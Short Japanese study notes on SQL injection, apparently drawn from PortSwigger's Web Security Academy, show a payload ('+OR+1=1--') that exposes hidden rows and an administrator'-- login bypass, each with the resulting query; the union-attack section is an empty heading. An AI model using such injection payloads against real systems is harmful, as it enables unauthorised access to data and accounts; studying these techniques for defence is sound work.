# サイト

https://portswigger.net/web-security/sql-injection

## Retrieving hidden data

URLのパラメータを工夫して、
サーバ側で実行されるSQLに細工すると、通常では見えないデータが見えることがある。

通常のリクエストで実行されるSQL
```https://insecure-website.com/products?category=Gifts```
->
```SELECT * FROM products WHERE category = 'Gifts' AND released = 1```

```'```と```--```	を上手くつかうと、常に成立する条件式にできる。

```https://insecure-website.com/products?category=Gifts'+OR+1=1--```
->
```SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1```

## Subverting application logic

SQL Injection でパスワード判定を読み飛ばすことができる。

通常のログイン
```SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'```

SQLIを使うと、
```
User: administrator'--
Pass: tekitou
```
->
```SELECT * FROM users WHERE username = 'administrator'--' AND password = tekitou'```

## SQL Injection Uniton Attack




